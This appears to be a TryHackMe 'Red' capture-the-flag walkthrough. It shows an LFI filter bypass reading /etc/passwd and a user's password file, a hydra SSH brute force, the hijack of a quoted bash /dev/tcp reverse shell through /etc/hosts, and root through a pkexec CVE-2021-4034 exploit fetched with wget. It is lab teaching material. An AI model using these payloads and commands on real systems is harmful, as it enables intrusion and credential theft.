
## Overview

**Platform**: TryHackMe

**Category**: Linux / Web

**Difficulty**: Easy

**Vulnerabilities**: LFI / Arbitrary file read / Local privilege escalation

**Techniques:** Path traversal, connection hijacking

---

## Enumeration

* I began by adding the vulnerable machine's IP to my attacking machine's `/etc/hosts` file as `red.thm`.

### Nmap

```Shell

nmap red.thm -v -p-

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

nmap red.thm -v -sV -p 22,80

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

```

### Investigating the Website

![](./Attachments/red.thm.png)

* The query string in the URL (`index.php?page=home.html`) immediately stood out. However, I also wanted to investigate other possibilities.

#### Testing the contact form

![](./Attachments/contact-form.png)

* Pressing send on the contact form triggers another GET request to `index.php` which just redirects back to the home page.

#### Gobuster

* Chose to run a gobuster directory enum to discover potential low-hanging fruit:

```Shell

gobuster dir -u http://red.thm/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/big.txt
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://red.thm/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/seclists/Discovery/Web-Content/big.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/.htpasswd            (Status: 403) [Size: 272]
/.htaccess            (Status: 403) [Size: 272]
/assets               (Status: 301) [Size: 303] [--> http://red.thm/assets/]
/readme.md            (Status: 200) [Size: 675]
/server-status        (Status: 403) [Size: 272]
Progress: 20481 / 20482 (100.00%)
===============================================================
Finished
===============================================================
```

**Assets:**

![](./Attachments/gobuster-assets.png)

**Contents of readme:**

![](./Attachments/gobuster-readme.png)

* The files contained information about the template used for putting together the website for the challenge. Once I'd ruled out `/assets` and `/readme.md`, I dropped that angle. 


---

## Initial Access / First Flag

### Reading files
 
Returning to the URL, I tried basic path traversal techniques, such as `../../../../etc/passwd`, to read sensitive files. This simply redirected me to the `home.html` page.

I discovered this [article](https://www.invicti.com/learn/local-file-inclusion-lfi) which discussed LFI by abusing PHP wrappers. The article also provided a sample payload for retrieving the contents of index.php:

```
/index.php?page=php://filter/convert.base64-encode/resource=index.php 
```

I utilised BurpSuite's repeater to send a request to test the payload:

![](./Attachments/index-php.png)

This returned the contents of index.php base64 encoded. I used cyberchef to decode it which yielded the following:

```
<?php 

function sanitize_input($param) {
    $param1 = str_replace("../","",$param);
    $param2 = str_replace("./","",$param1);
    return $param2;
}

$page = $_GET['page'];
if (isset($page) && preg_match("/^[a-z]/", $page)) {
    $page = sanitize_input($page);
    readfile($page);
} else {
    header('Location: /index.php?page=home.html');
}

?>
```

* This reveals that there is some rudimentary input sanitisation in place.
* In total, the `sanitize_input` function removes 3 `.` and 2 `/`.  The results are not rescanned, so in order to end up with  `../` we need a total of 5 `.` and 3 `/`
* `preg_match("/^[a-z]/", $page)` simply required the string to start with a lowercase letter.

**Test payload:**

```
/index.php?page=assets/.....///index.php 
```

![](./Attachments/test-payload.png)

It works!

**Reading /etc/passwd:**

```
/index.php?page=assets/.....///.....///.....///.....///etc/passwd
```

![](./Attachments/etc-passwd.png)

As the challenge is called `Red` and we are in the shoes of `Blue`, I looked for these users. They were found at the bottom of the file.

I first tried pulling files out of `.ssh` (e.g. `id_rsa`), but had no luck there. Moving on to other common home directory files, I eventually landed on `.bash_history`

```
/index.php?page=assets/.....///.....///.....///.....///home/blue/.bash_history
```

**Contents:**

```Bash
echo "Red rules"
cd
hashcat --stdout .reminder -r /usr/share/hashcat/rules/best64.rule > passlist.txt
cat passlist.txt
rm passlist.txt
sudo apt-get remove hashcat -y
```

![](./Attachments/reminder.png)

### Gaining Access

**Reading `.reminder`:**

```
/index.php?page=assets/.....///.....///.....///.....///home/blue/.reminder
```

Reveals the following: 

```
sup3r_p@s$w0rd!
```

I found out that the command `hashcat --stdout .reminder -r /usr/share/hashcat/rules/best64.rule > passlist.txt` was used to generate a list of permutations of the original password. By replicating the command with the original password (located in the `.reminder` file), I was able to generate a list of passwords:

```Bash
hashcat --stdout password.txt -r /usr/share/hashcat/rules/best64.rule > passlist.txt
```

Brute-forcing my way in:

```Bash
hydra -l blue -P passlist.txt <VULNERABLE_MACHINE_IP> ssh
```

**Hydra found a working combination:**

*The password changes periodically as hinted at in the room description. Hydra can be used to crack the different variations using the password list that was generated earlier.*

```Bash
[22][ssh] host: 10.113.187.84   login: blue   password: thesup3r_p@s$w0rd!
```

**Success!**

![](Attachments/flag1.png)

---

## Access as Red / Second Flag

Having been disconnected from the host a few times, I eventually realised there is a process/program running in the background. 

![](./Attachments/taunts.png)

I tried looking at the `crontab` and `cron.d`, but nothing really stood out. Eventually, I ran `ps aux` which revealed the following **process**:

```Shell
USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND

red        18418  0.0  0.1   6972  2672 ?        S    10:57   0:00 bash -c nohup bash -i >& /dev/tcp/redrules.thm/9001 0>&1 &
```

As the process is tied to a domain name called `redrules.thm`, I decided to investigate the vulnerable machine's `/etc/hosts` file. 

**/etc/hosts:**

```Shell
127.0.0.1 localhost
127.0.1.1 red
192.168.0.1 redrules.thm

# The following lines are desirable for IPv6 capable hosts
::1     ip6-localhost ip6-loopback
fe00::0 ip6-localnet
ff00::0 ip6-mcastprefix
ff02::1 ip6-allnodes
ff02::2 ip6-allrouter
```

Looking at the file contents, there is an IP tied to the domain name. However, after a bit of investigating, the IP in question is not in use as it is unreachable.

```Shell
ls -la /etc/hosts -rw-r--rw- 1 root adm 242 Nov 17 11:00 /etc/hosts
```

`/etc/hosts` should be writable. Curiously, trying to edit the file contents fails. After looking into why, I discovered it may be tied to file attributes. 

```Shell
lsattr /etc/hosts
-----a--------e----- /etc/hosts
```

**a** = append only (explains why the file cannot be edited in an editor)

**Appending the attacking machine's IP to /etc/hosts:**

*This might have to be repeated a few times. I presume the machine resets periodically which also resets the file contents to its original state.*

```Shell
echo <ATTACKING_MACHINE'S_IP> redrules.thm >> /etc/hosts
```


![](Attachments/append.png)

**Started a listener on my attacking machine:**

```Shell
nc -lvnp 9001
```

I received a connection as `red` after waiting for a while:

![](Attachments/red-connection.png)

**Upgrading the shell to a full TTY:**

https://0xffsec.com/handbook/shells/full-tty/

```Shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

`CTL + Z`

```Shell
stty raw -echo && fg
```

**Flag 2:**

![](./Attachments/flag2.png)

---

## Access as root / Third Flag

 The `.git` directory (seen in the previous screenshot) seemed interesting, so I decided to investigate it.

![](Attachments/pkexec.png)

 Looking up pkexec, there is a CVE tied to polkit's `pkexec` utility: https://nvd.nist.gov/vuln/detail/cve-2021-4034

The version located in `red`'s home directory appears to be vulnerable;

![](Attachments/pkexec-ver.png)

After trying out a few PoCs, I eventually discovered this one which ended up working: https://github.com/joeammond/CVE-2021-4034/blob/main/CVE-2021-4034.py

As the program is pointed at the default location of `/usr/bin/pkexec`, it has to be edited slightly for this challenge by pointing it at `/home/red/.git/pkexec`.

I got the exploit onto the vulnerable machine via http server. 

**Starting http server on the attacking machine:**

```Shell
sudo python3 -m http.server 8080
```

**Getting the exploit on the machine (used the /tmp directory):**

```Shell
wget http://<ATTACKING_IP>:8080/CVE-2021-4034.py
```

**Running the program & getting access as root:**

![](Attachments/root.png)

![](Attachments/flag3.png)

---

